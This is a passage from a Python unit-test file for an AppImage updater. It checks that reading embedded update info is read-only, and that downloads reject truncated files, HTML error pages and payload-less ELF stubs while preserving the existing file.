            app = Path(td) / "Invoke.Community.Edition-latest.AppImage"
            blob = self._build_synthetic_appimage(payload_size=2 * 1024 * 1024)
            app.write_bytes(blob)

            st_before = app.stat()
            sha_before = hashlib.sha256(app.read_bytes()).hexdigest()

            upd = ae.read_embedded_upd_info(app)
            self.assertEqual(
                upd,
                "gh-releases-zsync|invoke-ai|InvokeAI|latest|Invoke-*x86_64.AppImage.zsync",
            )
            # Call twice to be 100% certain repeated scans are idempotent & read-only
            self.assertEqual(ae.read_embedded_upd_info(app), upd)

            st_after = app.stat()
            sha_after = hashlib.sha256(app.read_bytes()).hexdigest()
            self.assertEqual(st_after.st_size, st_before.st_size)
            self.assertEqual(st_after.st_ino, st_before.st_ino)
            self.assertEqual(st_after.st_mtime_ns, st_before.st_mtime_ns)
            self.assertEqual(sha_after, sha_before)

            # Also verify a real system ELF64 binary with appended SquashFS payload is never mutated
            sys_elf = Path("/usr/bin/true") if Path("/usr/bin/true").is_file() else Path("/bin/true")
            if sys_elf.is_file():
                real_app = Path(td) / "RealElf-1.0.AppImage"
                real_blob = sys_elf.read_bytes() + b"hsqs" + b"\x00" * 131072
                real_app.write_bytes(real_blob)
                rst_before = real_app.stat()
                rsha_before = hashlib.sha256(real_blob).hexdigest()
                is_elf, elf_end, fsize, sections = ae._parse_elf_headers_readonly(real_app)
                self.assertTrue(is_elf)
                self.assertGreater(elf_end, 0)
                self.assertGreater(fsize, elf_end + 4096)
                self.assertIn(b".text", sections)
                ae.read_embedded_upd_info(real_app)
                rst_after = real_app.stat()
                self.assertEqual(rst_after.st_size, rst_before.st_size)
                self.assertEqual(rst_after.st_ino, rst_before.st_ino)
                self.assertEqual(rst_after.st_mtime_ns, rst_before.st_mtime_ns)
                self.assertEqual(hashlib.sha256(real_app.read_bytes()).hexdigest(), rsha_before)

    def test_download_with_progress_rejects_truncation_and_preserves_existing(self):
        import hashlib
        import io
        from unittest import mock
        from chameleon import appimage_engine as ae

        class _FakeResp:
            def __init__(self, data: bytes, content_length: int | None = None):
                self._buf = io.BytesIO(data)
                self.headers = {}
                if content_length is not None:
                    self.headers["Content-Length"] = str(content_length)

            def read(self, n: int = -1) -> bytes:
                return self._buf.read(n)

            def __enter__(self):
                return self

            def __exit__(self, *exc):
                return False

        with tempfile.TemporaryDirectory() as td:
            dest = Path(td) / "WorkingApp.AppImage"
            orig_blob = self._build_synthetic_appimage(payload_size=131072)
            dest.write_bytes(orig_blob)
            orig_sha = hashlib.sha256(orig_blob).hexdigest()
            part_file = dest.with_suffix(dest.suffix + ".part")

            # Case A: Network drop / short Content-Length
            with mock.patch.object(
                ae.urllib.request,
                "urlopen",
                return_value=_FakeResp(orig_blob[:80000], content_length=len(orig_blob)),
            ):
                with self.assertRaises(OSError) as ctx:
                    ae._download_with_progress("https://example.invalid/app.AppImage", dest)
                self.assertIn("Incomplete/truncated", str(ctx.exception))
            self.assertFalse(part_file.exists())
            self.assertEqual(hashlib.sha256(dest.read_bytes()).hexdigest(), orig_sha)

            # Case B: HTML error page instead of ELF AppImage
            html_err = (b"<!DOCTYPE html><html><body>502 Bad Gateway</body></html>" * 2000)
            with mock.patch.object(
                ae.urllib.request,
                "urlopen",
                return_value=_FakeResp(html_err, content_length=len(html_err)),
            ):
                with self.assertRaises(OSError) as ctx:
                    ae._download_with_progress("https://example.invalid/app.AppImage", dest)
                self.assertIn("not a valid ELF", str(ctx.exception))
            self.assertFalse(part_file.exists())
            self.assertEqual(hashlib.sha256(dest.read_bytes()).hexdigest(), orig_sha)

            # Case C: ELF runtime stub with NO embedded SquashFS payload (truncated AppImage)
            # Pad ELF stub inside a valid section? Better: use real ELF binary >= 65536 bytes or synthetic stub >= 65536 bytes
            import struct
            big_upd = b"gh-releases-zsync|a|b|latest|x.zsync"
            shstr = b"\x00.shstrtab\x00.upd_info\x00".ljust(64, b"\x00")
            upd_big = (big_upd + b"\x00").ljust(70000, b"\x00")
            shoff = 64 + len(shstr) + len(upd_big)
            ehdr = struct.pack(
                "<16sHHIQQQIHHHHHH",
                b"\x7fELF" + bytes([2, 1, 1, 0]) + b"AI\x02" + b"\x00" * 5,
                2, 62, 1, 0, 0, shoff, 0, 64, 0, 0, 64, 3, 1,
            )
            sh0 = struct.pack("<IIQQQQIIQQ", 0, 0, 0, 0, 0, 0, 0, 0, 0, 0)
            sh1 = struct.pack("<IIQQQQIIQQ", 1, 3, 0, 0, 64, len(shstr), 0, 0, 1, 0)
            sh2 = struct.pack("<IIQQQQIIQQ", 11, 1, 0, 0, 128, len(upd_big), 0, 0, 1, 0)
            stub_only = ehdr + shstr + upd_big + sh0 + sh1 + sh2
            self.assertGreater(len(stub_only), 65536)
            with mock.patch.object(
                ae.urllib.request,
                "urlopen",
                return_value=_FakeResp(stub_only, content_length=len(stub_only)),
            ):
                with self.assertRaises(OSError) as ctx:
                    ae._download_with_progress("https://example.invalid/app.AppImage", dest)
                self.assertIn("missing its embedded filesystem payload", str(ctx.exception))
            self.assertFalse(part_file.exists())
            self.assertEqual(hashlib.sha256(dest.read_bytes()).hexdigest(), orig_sha)

            # Case D: Complete valid AppImage succeeds atomically
            new_blob = self._build_synthetic_appimage(
                upd_info=b"gh-releases-zsync|owner|newapp|latest|New-*x86_64.AppImage.zsync",
                payload_size=196608,
            )
            new_sha = hashlib.sha256(new_blob).hexdigest()
            with mock.patch.object(
                ae.urllib.request,
                "urlopen",
                return_value=_FakeResp(new_blob, content_length=len(new_blob)),
            ):
                got_sha, _etag, _lm = ae._download_with_progress("https://example.invalid/new.AppImage", dest)
            self.assertEqual(got_sha, new_sha)
            self.assertEqual(hashlib.sha256(dest.read_bytes()).hexdigest(), new_sha)
            self.assertFalse(part_file.exists())
            self.assertTrue(os.access(dest, os.X_OK))

if __name__ == "__main__":
    unittest.main()
